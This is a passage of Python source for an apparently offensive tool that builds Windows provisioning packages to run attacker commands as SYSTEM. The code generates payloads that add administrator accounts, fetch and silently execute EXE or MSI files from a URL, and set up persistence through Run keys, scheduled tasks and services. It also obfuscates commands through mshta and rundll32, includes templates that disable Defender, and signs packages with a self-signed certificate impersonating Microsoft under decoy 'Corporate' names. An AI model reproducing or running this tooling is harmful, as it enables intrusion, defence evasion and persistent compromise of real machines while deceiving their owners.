    key_path = {
        "run":          r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
        "runonce":      r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce",
        "user-run":     r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
        "user-runonce": r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce",
    }[key]
    cmd_esc = command.replace('"', r'\"')
    return f'reg add "{key_path}" /v {value_name} /t REG_SZ /d "{cmd_esc}" /f'


# ═══════════════════════════════════════════════════════════════════════════
#  WINDOWS-SIDE BUILD SCRIPTS
# ═══════════════════════════════════════════════════════════════════════════

BUILD_CMD = r"""@echo off
REM Launcher - hands off to build.ps1
powershell -NoProfile -ExecutionPolicy Bypass -File "%~dp0build.ps1"
"""

BUILD_PS1 = r"""$ErrorActionPreference = 'Stop'
$ProjectDir = Split-Path -Parent $MyInvocation.MyCommand.Definition
$OutPpkg = Join-Path $ProjectDir 'out.ppkg'
$CustXml = Join-Path $ProjectDir 'Customizations.xml'
$EncXml  = Join-Path $ProjectDir 'Customizations.enc.xml'

# 1. Rewrite Customizations.xml natively (correct encoding/line endings)
$XmlContent = @'
__XML_CONTENT__
'@
$Utf8NoBom = New-Object System.Text.UTF8Encoding $false
[System.IO.File]::WriteAllText($CustXml, $XmlContent, $Utf8NoBom)
Write-Host "[+] Wrote Customizations.xml ($(($XmlContent -split '`n').Count) lines)"

# 2. DPAPI-encrypt (workaround for ICD's broken plaintext fallback path)
Add-Type -AssemblyName System.Security
$plain = [System.IO.File]::ReadAllBytes($CustXml)
$enc = [System.Security.Cryptography.ProtectedData]::Protect(
    $plain, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
[System.IO.File]::WriteAllBytes($EncXml, $enc)
Write-Host "[+] DPAPI-encrypted -> $($enc.Length) bytes"

# 3. Locate ICD.exe and the store file
$Icd = 'C:\Program Files (x86)\Windows Kits\10\Assessment and Deployment Kit\Imaging and Configuration Designer\x86\ICD.exe'
$Store = 'C:\Program Files (x86)\Windows Kits\10\Assessment and Deployment Kit\Imaging and Configuration Designer\x86\Microsoft-Desktop-Provisioning.dat'
$Sku = 'C:\Program Files (x86)\Windows Kits\10\Assessment and Deployment Kit\Imaging and Configuration Designer\x86\Microsoft-Desktop-Provisioning.sku.xml'

if (-not (Test-Path $Icd))   { Write-Host '[!] ICD.exe not found. Install Windows ADK.' -ForegroundColor Red; exit 1 }
if (-not (Test-Path $Sku))   {
    Write-Host '[!] Missing Microsoft-Desktop-Provisioning.sku.xml' -ForegroundColor Red
    Write-Host '    Run setup.cmd (as Administrator) once to install it.' -ForegroundColor Yellow
    exit 1
}

# 4. Invoke ICD via ProcessStartInfo
$IcdArgs = '/Build-ProvisioningPackage /CustomizationXML:"' + $EncXml + '" ' +
           '/PackagePath:"' + $OutPpkg + '" ' +
           '/StoreFile:"' + $Store + '" +Overwrite'
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = $Icd
$psi.Arguments = $IcdArgs
$psi.UseShellExecute = $false
$psi.RedirectStandardOutput = $true
$psi.RedirectStandardError = $true
Write-Host "[+] Building $OutPpkg ..."
$proc = [System.Diagnostics.Process]::Start($psi)
$stdout = $proc.StandardOutput.ReadToEnd()
$stderr = $proc.StandardError.ReadToEnd()
$proc.WaitForExit()
if ($stdout) { Write-Host $stdout }
if ($stderr) { Write-Host $stderr -ForegroundColor Yellow }
if ($proc.ExitCode -ne 0) { Write-Host '[!] ICD failed.' -ForegroundColor Red; exit 1 }

# 5. Clean the encrypted temp file
Remove-Item $EncXml -Force -ErrorAction SilentlyContinue

__SIGN_BLOCK__

Write-Host "[+] Success: $OutPpkg ($((Get-Item $OutPpkg).Length) bytes)" -ForegroundColor Green
"""

SIGN_PS1_BLOCK = r"""# 6. Sign the package if PFX is present
$PfxFile = Join-Path $ProjectDir 'signing.pfx'
if (Test-Path $PfxFile) {
    $SignTools = Get-ChildItem 'C:\Program Files (x86)\Windows Kits\10\bin\*\x64\signtool.exe' -EA SilentlyContinue | Sort-Object FullName -Descending
    if ($SignTools) {
        $st = $SignTools[0].FullName
        __PFX_PWD_LINE__
        & $st sign /f $PfxFile /p $PfxPwd /fd SHA256 $OutPpkg 2>&1 | Out-Null
        if ($LASTEXITCODE -eq 0) { Write-Host '[+] Package signed' -ForegroundColor Green }
        else { Write-Host '[!] Signing failed (signtool exit code: ' $LASTEXITCODE ')' -ForegroundColor Yellow }
    } else {
        Write-Host '[!] signtool.exe not found - install Windows SDK to sign' -ForegroundColor Yellow
    }
}
"""

GENCERT_PS1 = r"""# Generate a self-signed code-signing certificate for ppkg signing.
# Run once on the build machine. Then use signing.pfx with build.cmd.
param(
    [string]$Subject = "CN=Microsoft Corporation, O=Microsoft Corporation, L=Redmond, S=Washington, C=US",
    [string]$Password = "ppkg"
)
$cert = New-SelfSignedCertificate -Type CodeSigningCert `
    -Subject $Subject `
    -NotAfter (Get-Date).AddYears(5) `
    -CertStoreLocation Cert:\CurrentUser\My `
    -KeyUsage DigitalSignature `
    -TextExtension @("2.5.29.37={text}1.3.6.1.5.5.7.3.3")
$pwd = ConvertTo-SecureString -String $Password -AsPlainText -Force
Export-PfxCertificate -Cert $cert -FilePath ".\signing.pfx" -Password $pwd | Out-Null
Export-Certificate -Cert $cert -FilePath ".\signing.cer" | Out-Null
Write-Host "[+] Created signing.pfx (password: $Password)"
Write-Host "    Install signing.cer in target's Trusted People store for trusted apply"
"""

SETUP_CMD = r"""@echo off
REM One-time setup - installs Microsoft-Desktop-Provisioning.sku.xml into
REM the Windows ADK ICD folder. Requires Administrator.
setlocal EnableDelayedExpansion
set "DEST=C:\Program Files (x86)\Windows Kits\10\Assessment and Deployment Kit\Imaging and Configuration Designer\x86\Microsoft-Desktop-Provisioning.sku.xml"
set "SRC=%~dp0Microsoft-Desktop-Provisioning.sku.xml"

if not exist "!SRC!" (
    echo [!] Source file missing: !SRC!
    exit /b 1
)
if exist "!DEST!" (
    echo [i] sku.xml already installed
    exit /b 0
)
copy /Y "!SRC!" "!DEST!" >nul 2>&1
if errorlevel 1 (
    echo [!] Copy failed. Run this script as Administrator.
    exit /b 1
)
echo [+] Installed: !DEST!
"""


# ═══════════════════════════════════════════════════════════════════════════
#  PROJECT WRITER
# ═══════════════════════════════════════════════════════════════════════════

def _write(path: Path, content: str) -> None:
    """UTF-8 no BOM, CRLF line endings (Windows-native)."""
    data = content.replace("\r\n", "\n").replace("\n", "\r\n").encode("utf-8")
    path.write_bytes(data)


def write_project(
    project_dir: Path,
    package_name: str,
    common_block: str,
    project_readme: str,
    version: str = "1.0",
    bundled: Path = None,
    sign: bool = False,
    pfx_password: str = None,
    pfx_path: Path = None,
) -> None:
    project_dir.mkdir(parents=True, exist_ok=True)
    pkg_id = str(uuid.uuid4())

    xml_content = CUSTOMIZATIONS_TEMPLATE.format(
        package_id=pkg_id,
        package_name=xml_escape(package_name),
        common_block=common_block,
        version=version,
    )
    _write(project_dir / "Customizations.xml", xml_content)
    _write(project_dir / "Package.xml", PACKAGE_TEMPLATE.format(
        package_id=pkg_id, package_name=xml_escape(package_name),
        version=version))
    _write(project_dir / "Microsoft-Desktop-Provisioning.sku.xml", SKU_XML)
    _write(project_dir / "setup.cmd", SETUP_CMD)
    _write(project_dir / "build.cmd", BUILD_CMD)

    # Build signing block
    if sign:
        if pfx_password:
            pwd_line = f"$PfxPwd = '{pfx_password}'"
        else:
            pwd_line = "$PfxPwd = Read-Host 'PFX password' -AsSecureString"
            pwd_line += "\n        $BSTR = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($PfxPwd)"
            pwd_line += "\n        $PfxPwd = [Runtime.InteropServices.Marshal]::PtrToStringAuto($BSTR)"
        sign_block = SIGN_PS1_BLOCK.replace("__PFX_PWD_LINE__", pwd_line)
        _write(project_dir / "gencert.ps1", GENCERT_PS1)
    else:
        sign_block = ""

    build_ps1 = BUILD_PS1.replace("__XML_CONTENT__", xml_content)
    build_ps1 = build_ps1.replace("__SIGN_BLOCK__", sign_block)
    _write(project_dir / "build.ps1", build_ps1)
    _write(project_dir / "README.md", project_readme)

    if bundled is not None:
        shutil.copy2(bundled, project_dir / bundled.name)

    if sign and pfx_path and pfx_path.is_file():
        shutil.copy2(pfx_path, project_dir / "signing.pfx")


# ═══════════════════════════════════════════════════════════════════════════
#  SUBCOMMAND HANDLERS
# ═══════════════════════════════════════════════════════════════════════════

def _finalize(args, cmdline, readme, default_pkg_name,
              drop_path=None, bundled=None):
    """Common finalization: dry-run check, metadata resolution, write project."""
    if getattr(args, "dry_run", False):
        print("[*] Dry run - generated CommandLine:")
        print(cmdline)
        print()
        print("[*] XML-escaped:")
        print(xml_escape(cmdline))
        return 0

    pkg_name = _resolve_package_name(args, default_pkg_name)
    version = _random_version() if getattr(args, "random_meta", False) else "1.0"
    common = CMD_COMMON.format(cmdline=xml_escape(cmdline))

    write_project(
        args.output_dir, pkg_name, common, readme,
        version=version,
        bundled=bundled,
        sign=getattr(args, "sign", False),
        pfx_password=getattr(args, "pfx_password", None),
        pfx_path=getattr(args, "pfx", None),
    )
    return 0


def _build_payload(runtime, vbs_parts_fn, js_parts_fn, cmd_fn,
                   args, drop_path=None):
    """Unified payload assembly: evasion + payload + cleanup for any runtime."""
    obf = getattr(args, "obfuscate", False)

    if runtime == "mshta":
        ev = _evasion_vbs(args, obf)
        payload = vbs_parts_fn(obf)
        cl = _cleanup_vbs(args, drop_path, obf)
        return _assemble_mshta(ev + payload + cl)

    elif runtime == "rundll32":
        ev = _evasion_js(args, obf)
        payload = js_parts_fn(obf)
        cl = _cleanup_js(args, drop_path, obf)
        return _assemble_rundll32(ev + payload + cl)

    else:
        cmdline = cmd_fn()
        cmdline = _apply_cmd_evasion(cmdline, args, drop_path)
        cmdline = _apply_lolbin_wrapper(cmdline, runtime)
        return cmdline


# --- user -----------------------------------------------------------------

def cmd_user(args):
    obf = getattr(args, "obfuscate", False)
    runtime = args.runtime

    def vbs_fn(o): return _gen_user_vbs(args.username, args.password, args.group, o)
    def js_fn(o): return _gen_user_js(args.username, args.password, args.group, o)
    def cmd_fn(): return _gen_user_ps(args.username, args.password, args.group, args)

    cmdline = _build_payload(runtime, vbs_fn, js_fn, cmd_fn, args)

    mechanism = {
        "powershell": "PowerShell New-LocalUser",
        "mshta": "ADSI COM via mshta VBScript",
        "rundll32": "ADSI COM via rundll32 JScript",
    }.get(runtime, f"ADSI via {runtime}")

    readme = (
        f"# User provisioning package\n\n"
        f"Creates local user **{args.username}** in **{args.group}**.\n"
        f"Mechanism: {mechanism}\n\n"
        f"## Build\n\n1. `setup.cmd` (first time, elevated)\n2. `build.cmd`\n\n"
        f"## Apply\n\n```\nInstall-ProvisioningPackage -PackagePath .\\out.ppkg "
        f"-QuietInstall -ForceInstall\n```\n"
    )

    rc = _finalize(args, cmdline, readme, "Corporate Account Provisioning")
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] User payload:  {args.output_dir}")
        print(f"    User={args.username}  Group={args.group}  Runtime={runtime}")
    return rc


# --- msi ------------------------------------------------------------------

def cmd_msi(args):
    if not args.msi_url and not args.msi:
        sys.stderr.write("[!] must pass either --msi <file> or --msi-url <url>\n")
        return 1
    if args.msi_url and args.msi:
        sys.stderr.write("[!] pass ONE of --msi or --msi-url, not both\n")
        return 1

    obf = getattr(args, "obfuscate", False)
    runtime = args.runtime
    drop_path = _random_drop_path("msi")

    if args.msi:
        if not args.msi.is_file():
            sys.stderr.write(f"[!] MSI not found: {args.msi}\n")
            return 1
        data = args.msi.read_bytes()
        b64 = base64.b64encode(data).decode()

        def vbs_fn(o): return _gen_msi_embed_vbs(b64, args.silent_args, drop_path, o)
        def js_fn(o): return _gen_msi_embed_js(b64, args.silent_args, drop_path, o)
        def cmd_fn():
            return (
                f"cmd /c echo {b64}>{drop_path}.b64 && "
                f"certutil -decode {drop_path}.b64 {drop_path} >nul 2>&1 && "
                f"msiexec /i {drop_path} {args.silent_args} && "
                f"del /f {drop_path}.b64 2>nul"
            )
        mode = f"embed ({args.msi.name}, {len(data):,} bytes)"
        source = str(args.msi)
    else:
        def vbs_fn(o): return _gen_msi_url_vbs(args.msi_url, args.silent_args, drop_path, o)
        def js_fn(o): return _gen_msi_url_js(args.msi_url, args.silent_args, drop_path, o)
        def cmd_fn():
            return (
                f'powershell -NoP -c "Invoke-WebRequest -Uri \'{args.msi_url}\' '
                f"-OutFile '{drop_path}'; "
                f'Start-Process msiexec -ArgumentList \'/i {drop_path} {args.silent_args}\' '
                f'-Wait -WindowStyle Hidden"'
            )
        mode = "url-fetch"
        source = args.msi_url

    cmdline = _build_payload(runtime, vbs_fn, js_fn, cmd_fn, args, drop_path)

    readme = (
        f"# MSI-install provisioning package\n\n"
        f"Mode: {mode} via {runtime}\nSource: {source}\n"
        f"Drop path: {drop_path}\n\n"
        f"## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme, "Corporate Software Deployment",
                   drop_path=drop_path)
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] MSI payload:  {args.output_dir}")
        print(f"    Mode={mode}  Runtime={runtime}")
    return rc


# --- exe ------------------------------------------------------------------

def cmd_exe(args):
    if not args.exe_url and not args.exe:
        sys.stderr.write("[!] must pass either --exe <file> or --exe-url <url>\n")
        return 1
    if args.exe_url and args.exe:
        sys.stderr.write("[!] pass ONE of --exe or --exe-url, not both\n")
        return 1

    obf = getattr(args, "obfuscate", False)
    runtime = args.runtime
    exe_args = args.exe_args or ""

    if args.spoof_name:
        drop_path = random.choice(DROP_DIRS) + "\\" + args.spoof_name
    else:
        drop_path = _random_drop_path("exe")

    if args.exe:
        if not args.exe.is_file():
            sys.stderr.write(f"[!] EXE not found: {args.exe}\n")
            return 1
        data = args.exe.read_bytes()
        b64 = base64.b64encode(data).decode()

        def vbs_fn(o): return _gen_exe_embed_vbs(b64, exe_args, drop_path, o)
        def js_fn(o): return _gen_exe_embed_js(b64, exe_args, drop_path, o)
        def cmd_fn():
            run = drop_path + (" " + exe_args if exe_args else "")
            return (
                f"cmd /c echo {b64}>{drop_path}.b64 && "
                f"certutil -decode {drop_path}.b64 {drop_path} >nul 2>&1 && "
                f'"{run}" && '
                f"del /f {drop_path}.b64 2>nul"
            )
        mode = f"embed ({args.exe.name}, {len(data):,} bytes)"
        source = str(args.exe)
    else:
        def vbs_fn(o): return _gen_exe_url_vbs(args.exe_url, exe_args, drop_path, o)
        def js_fn(o): return _gen_exe_url_js(args.exe_url, exe_args, drop_path, o)
        def cmd_fn():
            run = drop_path + (" " + exe_args if exe_args else "")
            return (
                f'powershell -NoP -c "Invoke-WebRequest -Uri \'{args.exe_url}\' '
                f"-OutFile '{drop_path}'; "
                f"Start-Process '{drop_path}' "
                + (f"-ArgumentList '{exe_args}' " if exe_args else "")
                + '-Wait -WindowStyle Hidden"'
            )
        mode = "url-fetch"
        source = args.exe_url

    cmdline = _build_payload(runtime, vbs_fn, js_fn, cmd_fn, args, drop_path)

    readme = (
        f"# EXE drop+exec provisioning package\n\n"
        f"Mode: {mode} via {runtime}\nSource: {source}\n"
        f"Drop path: {drop_path}\n"
        + (f"Spoofed name: {args.spoof_name}\n" if args.spoof_name else "")
        + (f"Arguments: {exe_args}\n" if exe_args else "")
        + f"\n## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme, "Corporate Agent Deployment",
                   drop_path=drop_path)
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] EXE payload:  {args.output_dir}")
        print(f"    Mode={mode}  Runtime={runtime}  Drop={drop_path}")
    return rc


# --- cmd ------------------------------------------------------------------

def cmd_cmd(args):
    obf = getattr(args, "obfuscate", False)
    runtime = args.runtime

    def vbs_fn(o):
        sh = _vbs_m("WScript.Shell", o)
        esc = args.command.replace('"', '""""')
        return [f'CreateObject({sh}).Run ""{esc}"",0,True']

    def js_fn(o):
        sh = _js_s("WScript.Shell", o)
        esc = args.command.replace("\\", "\\\\").replace('"', "\\u0022")
        return [f'new ActiveXObject({sh}).Run("{esc}",0)']

    def cmd_fn():
        cmd = args.command
        if runtime == "powershell":
            ps_ev = _evasion_ps(args)
            if ps_ev:
                cmd = "powershell -NoP -c \"" + ";".join(ps_ev) + ";" + cmd + '"'
        return cmd

    cmdline = _build_payload(runtime, vbs_fn, js_fn, cmd_fn, args)

    readme = (
        f"# Arbitrary-command provisioning package\n\n"
        f"Runs as SYSTEM: `{args.command}`\nRuntime: {runtime}\n\n"
        f"## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme, "Corporate Configuration Task")
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] Command payload:  {args.output_dir}")
        print(f"    Command:  {args.command}")
        print(f"    Runtime:  {runtime}")
    return rc


# --- run ------------------------------------------------------------------

def cmd_run(args):
    vn = args.value_name
    if vn is None:
        vn = random.choice(VALUE_NAME_POOL)

    cmdline = _gen_run_cmd(args.command, vn, args.key)
    cmdline = _apply_cmd_evasion(cmdline, args)

    key_display = {
        "run": r"HKLM\...\Run",
        "runonce": r"HKLM\...\RunOnce",
        "user-run": r"HKCU\...\Run",
        "user-runonce": r"HKCU\...\RunOnce",
    }[args.key]

    readme = (
        f"# Run/RunOnce provisioning package\n\n"
        f"Registry key: {key_display}\nValue name: {vn}\n"
        f"Command: `{args.command}`\n\n"
        f"## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme, "Corporate Startup Configuration")
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] Run/RunOnce payload:  {args.output_dir}")
        print(f"    Key={key_display}  Value={vn}")
    return rc


# --- schtask --------------------------------------------------------------

def cmd_schtask(args):
    obf = getattr(args, "obfuscate", False)
    runtime = args.runtime
    task_name = args.task_name
    if task_name is None:
        task_name = random.choice(TASK_NAME_POOL)

    inner_cmd = args.command
    schtask_cmd = _gen_schtask_cmd(
        inner_cmd, task_name, args.trigger,
        args.interval, args.run_as)

    if runtime in ("mshta", "rundll32"):
        def vbs_fn(o):
            sh = _vbs_m("WScript.Shell", o)
            esc = schtask_cmd.replace('"', '""""')
            return [f'CreateObject({sh}).Run ""cmd /c {esc}"",0,True']

        def js_fn(o):
            sh = _js_s("WScript.Shell", o)
            esc = schtask_cmd.replace("\\", "\\\\").replace('"', "\\u0022")
            return [f'new ActiveXObject({sh}).Run("cmd /c {esc}",0)']

        cmdline = _build_payload(runtime, vbs_fn, js_fn, lambda: schtask_cmd, args)
    else:
        cmdline = schtask_cmd
        cmdline = _apply_cmd_evasion(cmdline, args)
        cmdline = _apply_lolbin_wrapper(cmdline, runtime)

    readme = (
        f"# Scheduled task provisioning package\n\n"
        f"Task: `{task_name}`\nTrigger: {args.trigger}\n"
        f"Command: `{inner_cmd}`\nRun as: {args.run_as}\n\n"
        f"## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme, "Windows Task Scheduler Update")
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] Schtask payload:  {args.output_dir}")
        print(f"    Task={task_name}  Trigger={args.trigger}")
    return rc


# --- service --------------------------------------------------------------

def cmd_service(args):
    obf = getattr(args, "obfuscate", False)
    runtime = args.runtime

    svc_cmd = _gen_service_cmd(
        args.binpath, args.service_name, args.display_name,
        args.start_type)

    if runtime in ("mshta", "rundll32"):
        def vbs_fn(o):
            sh = _vbs_m("WScript.Shell", o)
            esc = svc_cmd.replace('"', '""""')
            return [f'CreateObject({sh}).Run ""cmd /c {esc}"",0,True']

        def js_fn(o):
            sh = _js_s("WScript.Shell", o)
            esc = svc_cmd.replace("\\", "\\\\").replace('"', "\\u0022")
            return [f'new ActiveXObject({sh}).Run("cmd /c {esc}",0)']

        cmdline = _build_payload(runtime, vbs_fn, js_fn, lambda: svc_cmd, args)
    else:
        cmdline = svc_cmd
        cmdline = _apply_cmd_evasion(cmdline, args)
        cmdline = _apply_lolbin_wrapper(cmdline, runtime)

    readme = (
        f"# Windows service provisioning package\n\n"
        f"Command: `sc create ... && sc start ...`\n"
        f"Start type: {args.start_type}\n\n"
        f"## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme, "System Service Configuration")
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] Service payload:  {args.output_dir}")
        print(f"    Start type={args.start_type}")
    return rc


# --- multi ----------------------------------------------------------------

def _dispatch_step(step, global_obfuscate=False):
    """Generate a raw command from a multi-step config entry."""
    stype = step["type"]
    runtime = step.get("runtime", "bare")
    obf = step.get("obfuscate", global_obfuscate)

    class FakeArgs:
        delay = None
        check_domain = False
        check_hostname = None
        check_uptime = None
        cleanup = False
        no_amsi = False
        no_etw = False
        obfuscate = obf

    fa = FakeArgs()

    if stype == "cmd":
        command = step["command"]
        if runtime == "mshta":
            return _wrap_mshta(command, obf)
        elif runtime == "rundll32":
            return _wrap_rundll32(command, obf)
        return command

    elif stype == "user":
        u = step.get("username", "svc_support")
        p = step.get("password", "P@ssw0rd!")
        g = step.get("group", "Administrators")
        if runtime == "mshta":
            parts = _gen_user_vbs(u, p, g, obf)
            return _assemble_mshta(parts)
        elif runtime == "rundll32":
            parts = _gen_user_js(u, p, g, obf)
            return _assemble_rundll32(parts)
        return _gen_user_ps(u, p, g, fa)

    elif stype == "msi":
        sa = step.get("silent_args", "/qn /norestart")
        dp = _random_drop_path("msi")
        if "msi" in step and step["msi"]:
            data = Path(step["msi"]).read_bytes()
            b64 = base64.b64encode(data).decode()
            if runtime == "mshta":
                return _assemble_mshta(_gen_msi_embed_vbs(b64, sa, dp, obf))
            elif runtime == "rundll32":
                return _assemble_rundll32(_gen_msi_embed_js(b64, sa, dp, obf))
            return (f"cmd /c echo {b64}>{dp}.b64 && "
                    f"certutil -decode {dp}.b64 {dp} >nul 2>&1 && "
                    f"msiexec /i {dp} {sa}")
        else:
            url = step["msi_url"]
            if runtime == "mshta":
                return _assemble_mshta(_gen_msi_url_vbs(url, sa, dp, obf))
            elif runtime == "rundll32":
                return _assemble_rundll32(_gen_msi_url_js(url, sa, dp, obf))
            return (f'powershell -NoP -c "Invoke-WebRequest -Uri \'{url}\' '
                    f"-OutFile '{dp}'; msiexec /i {dp} {sa}\"")

    elif stype == "exe":
        ea = step.get("exe_args", "")
        dp = step.get("spoof_name", _random_drop_path("exe"))
        if not dp.startswith("C:"):
            dp = random.choice(DROP_DIRS) + "\\" + dp
        if "exe" in step and step["exe"]:
            data = Path(step["exe"]).read_bytes()
            b64 = base64.b64encode(data).decode()
            if runtime == "mshta":
                return _assemble_mshta(_gen_exe_embed_vbs(b64, ea, dp, obf))
            elif runtime == "rundll32":
                return _assemble_rundll32(_gen_exe_embed_js(b64, ea, dp, obf))
            run = dp + (" " + ea if ea else "")
            return (f"cmd /c echo {b64}>{dp}.b64 && "
                    f"certutil -decode {dp}.b64 {dp} >nul 2>&1 && {run}")
        else:
            url = step["exe_url"]
            if runtime == "mshta":
                return _assemble_mshta(_gen_exe_url_vbs(url, ea, dp, obf))
            elif runtime == "rundll32":
                return _assemble_rundll32(_gen_exe_url_js(url, ea, dp, obf))
            run = dp + (" " + ea if ea else "")
            return (f'powershell -NoP -c "Invoke-WebRequest -Uri \'{url}\' '
                    f"-OutFile '{dp}'; Start-Process '{dp}' -Wait\"")

    elif stype == "run":
        return _gen_run_cmd(
            step["command"],
            step.get("value_name"),
            step.get("key", "runonce"))

    elif stype == "schtask":
        return _gen_schtask_cmd(
            step["command"],
            step.get("task_name"),
            step.get("trigger", "logon"),
            step.get("interval"),
            step.get("run_as", "SYSTEM"))

    elif stype == "service":
        return _gen_service_cmd(
            step["binpath"],
            step.get("service_name"),
            step.get("display_name"),
            step.get("start_type", "auto"))

    else:
        sys.stderr.write(f"[!] Unknown step type: {stype}\n")
        return f"echo Unknown step type: {stype}"


def cmd_multi(args):
    if not args.config.is_file():
        sys.stderr.write(f"[!] Config not found: {args.config}\n")
        return 1

    config = json.loads(args.config.read_text())
    steps = config.get("steps", [])
    if not steps:
        sys.stderr.write("[!] No steps in config\n")
        return 1

    obf = getattr(args, "obfuscate", False)
    commands = []
    for i, step in enumerate(steps):
        cmd = _dispatch_step(step, obf)
        commands.append(cmd)
        print(f"    Step {i+1}/{len(steps)}: {step['type']} ({step.get('runtime', 'bare')})")

    # Build a batch script that runs all steps
    batch_lines = ["@echo off"]
    for i, cmd in enumerate(commands):
        batch_lines.append(f"REM Step {i+1}")
        batch_lines.append(cmd)
    batch_script = "\r\n".join(batch_lines)
    b64 = base64.b64encode(batch_script.encode()).decode()

    drop = _random_drop_path("cmd")

    # Handle long base64: split into chunks if needed
    chunk_size = 6000
    if len(b64) <= chunk_size:
        echo_part = f"echo {b64}>{drop}.b64"
    else:
        chunks = [b64[i:i+chunk_size] for i in range(0, len(b64), chunk_size)]
        echo_part = f"echo {chunks[0]}>{drop}.b64"
        for chunk in chunks[1:]:
            echo_part += f" && echo {chunk}>>{drop}.b64"

    # Apply evasion at the outer level
    evasion_checks = _evasion_cmd(args)
    cleanup_cmds = _cleanup_cmd(args)

    cmdline = (f"{echo_part} && "
               f"certutil -decode {drop}.b64 {drop} >nul 2>&1 && "
               f"{drop}")

    if evasion_checks:
        cmdline = " && ".join(evasion_checks) + " && " + cmdline
    if cleanup_cmds:
        cmdline += " & " + " & ".join(cleanup_cmds)
    cmdline = "cmd /c " + cmdline

    readme = (
        f"# Multi-payload provisioning package\n\n"
        f"Steps: {len(steps)}\nConfig: {args.config}\n\n"
        + "\n".join(f"- Step {i+1}: {s['type']}" for i, s in enumerate(steps))
        + f"\n\n## Build\n\n1. `setup.cmd` (first time)\n2. `build.cmd`\n"
    )

    rc = _finalize(args, cmdline, readme, "Corporate System Configuration")
    if rc == 0 and not getattr(args, "dry_run", False):
        print(f"[+] Multi payload:  {args.output_dir}  ({len(steps)} steps)")
    return rc


# --- template -------------------------------------------------------------

TEMPLATES = {
    "initial-access": {
        "description": "Disable Defender real-time monitoring + create admin user",
        "params": {
            "username": "svc_support",
            "password": None,
        },
        "steps": [
            {
                "type": "cmd",
                "command": (
                    "powershell -NoP -c \"Set-MpPreference "
                    "-DisableRealtimeMonitoring $true "
                    "-DisableIOAVProtection $true "
                    "-DisableBehaviorMonitoring $true "
                    "-DisableBlockAtFirstSeen $true "
                    "-DisableScriptScanning $true\""
                ),
                "runtime": "mshta",
            },
            {
                "type": "user",
                "username": "{username}",
                "password": "{password}",
                "group": "Administrators",
                "runtime": "mshta",
            },
        ],
    },
    "persistence-layered": {
        "description": "Layered persistence: scheduled task + Run key",
        "params": {
            "command": None,
        },
        "steps": [
            {
                "type": "schtask",
                "command": "{command}",
                "trigger": "logon",
            },
            {
                "type": "run",
                "command": "{command}",
                "key": "run",
            },
        ],
    },
    "deploy-exe": {
        "description": "Disable Defender + drop and execute an embedded EXE",
        "params": {
            "exe": None,
            "exe_args": "",
        },
        "steps": [
            {
                "type": "cmd",
                "command": (
                    "powershell -NoP -c \"Set-MpPreference "
                    "-DisableRealtimeMonitoring $true\""
                ),
                "runtime": "mshta",
            },
            {
                "type": "exe",
                "exe": "{exe}",
                "exe_args": "{exe_args}",
                "runtime": "mshta",
            },
        ],
    },
    "recon": {
        "description": "System recon: dump host info to a file",
        "params": {},
        "steps": [
            {
                "type": "cmd",
                "command": (
                    "cmd /c (hostname & ipconfig /all & net user & net localgroup "
                    "Administrators & systeminfo & tasklist /v) "
                    "> C:\\Windows\\Temp\\recon.txt 2>&1"
                ),
                "runtime": "bare",
            },
        ],
    },
}


def cmd_template(args):
    if args.list_templates:
        print("\nAvailable templates:\n")
        for name, info in TEMPLATES.items():
            params = info.get("params", {})
            required = [k for k, v in params.items() if v is None]
            opt = [f"{k}={v}" for k, v in params.items() if v is not None]
            print(f"  {name}")
            print(f"    {info['description']}")
            if required:
                print(f"    Required: {', '.join(required)}")
            if opt:
                print(f"    Optional: {', '.join(opt)}")
            print(f"    Steps: {len(info['steps'])}")
            print()
        return 0

    if not args.use:
        sys.stderr.write("[!] pass --list or --use <template>\n")
        return 1

    if args.use not in TEMPLATES:
        sys.stderr.write(f"[!] Unknown template: {args.use}\n")
        sys.stderr.write(f"    Available: {', '.join(TEMPLATES.keys())}\n")
        return 1

    if not args.output_dir:
        sys.stderr.write("[!] --use requires -o <output_dir>\n")
        return 1

    template = TEMPLATES[args.use]
    params = dict(template.get("params", {}))

    # Apply --param overrides
    for pstr in (args.param or []):
        if "=" not in pstr:
            sys.stderr.write(f"[!] Bad --param format: {pstr} (expected key=value)\n")
            return 1
        k, v = pstr.split("=", 1)
        params[k] = v

    # Check required params
    missing = [k for k, v in params.items() if v is None]
    if missing:
        sys.stderr.write(f"[!] Missing required params: {', '.join(missing)}\n")
        sys.stderr.write(f"    Use --param key=value\n")
        return 1

    # Resolve placeholders in steps
    steps = json.loads(json.dumps(template["steps"]))
    for step in steps:
        for key, val in step.items():
            if isinstance(val, str):
                for pname, pval in params.items():
                    val = val.replace(f"{{{pname}}}", str(pval))
                step[key] = val

    # Build as multi
    obf = getattr(args, "obfuscate", False)
    commands = []
    for i, step in enumerate(steps):
        cmd = _dispatch_step(step, obf)
        commands.append(cmd)
        print(f"    Step {i+1}/{len(steps)}: {step['type']} ({step.get('runtime', 'bare')})")

    batch_lines = ["@echo off"]
    for i, cmd in enumerate(commands):
        batch_lines.append(f"REM Step {i+1}")
        batch_lines.append(cmd)
    batch_script = "\r\n".join(batch_lines)
    b64 = base64.b64encode(batch_script.encode()).decode()

    drop = _random_drop_path("cmd")
